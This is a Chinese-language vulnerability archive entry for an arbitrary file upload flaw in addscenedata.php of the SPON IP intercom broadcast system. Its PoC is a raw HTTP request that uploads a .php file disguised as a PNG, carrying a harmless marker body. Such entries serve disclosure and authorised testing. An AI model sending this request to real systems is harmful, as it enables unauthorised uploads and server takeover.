---
title: SPON IP广播系统 addscenedata.php 任意文件上传漏洞
cve: ''
severity: 高危
type: 文件上传
vendor: ''
product: SPONIP广播系统
published: '2023-10-11'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/b17fb4f9-0725-481a-915f-49adcc42a021
biupoc_url: https://poc.biu.life/ti/o7MatwbOQJTe7valK0T2L4Btcu9Rg7iGKvNbNuBi5ZvtaFEkgYQgFVVoEgw4arsmeVJQkg-O8HhVfMGAicvd8XR_-NOnCj6C83TUYIqlCEczvqRwNkMK3A
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1SPON-IP%E7%BD%91%E7%BB%9C%E5%AF%B9%E8%AE%B2%E5%B9%BF%E6%92%AD%E7%B3%BB%E7%BB%9Faddscenedata.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2021-2738.html
- https://blog.csdn.net/qq_36618918/article/details/135474953
- https://cn-sec.com/archives/2356893.html
- https://cn-sec.com/archives/2863841.html
- https://blog.csdn.net/2301_82242296/article/details/137728319
- https://zhuanlan.zhihu.com/p/690554365
- https://github.com/zan8in/wy876-POC
---

# SPON IP广播系统 addscenedata.php 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/o7MatwbOQJTe7valK0T2L4Btcu9Rg7iGKvNbNuBi5ZvtaFEkgYQgFVVoEgw4arsmeVJQkg-O8HhVfMGAicvd8XR_-NOnCj6C83TUYIqlCEczvqRwNkMK3A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件上传
- **影响产品**：SPONIP广播系统
- **收录日期**：2023-10-11
- **PoC 状态**：Public

## 描述

世邦通信股份有限公司I SPON IP网络对讲广播系统 addscenedata.php 存在文件上传漏洞，攻击者可利用该漏洞获取服务器控制权限。

## PoC

```http
POST /php/addscenedata.php HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 197
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="upload"; filename="666666.php"
Content-Type: image/png

6666666666666666
------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

独立文件：[`pocs/2023/2023_spon-ip广播系统-addscenedata-php-任意文件上传漏洞.http`](../../pocs/2023/2023_spon-ip广播系统-addscenedata-php-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/b17fb4f9-0725-481a-915f-49adcc42a021
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1SPON-IP%E7%BD%91%E7%BB%9C%E5%AF%B9%E8%AE%B2%E5%B9%BF%E6%92%AD%E7%B3%BB%E7%BB%9Faddscenedata.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2021-2738.html
- https://blog.csdn.net/qq_36618918/article/details/135474953
- https://cn-sec.com/archives/2356893.html
- https://cn-sec.com/archives/2863841.html
- https://blog.csdn.net/2301_82242296/article/details/137728319
- https://zhuanlan.zhihu.com/p/690554365
- https://github.com/zan8in/wy876-POC
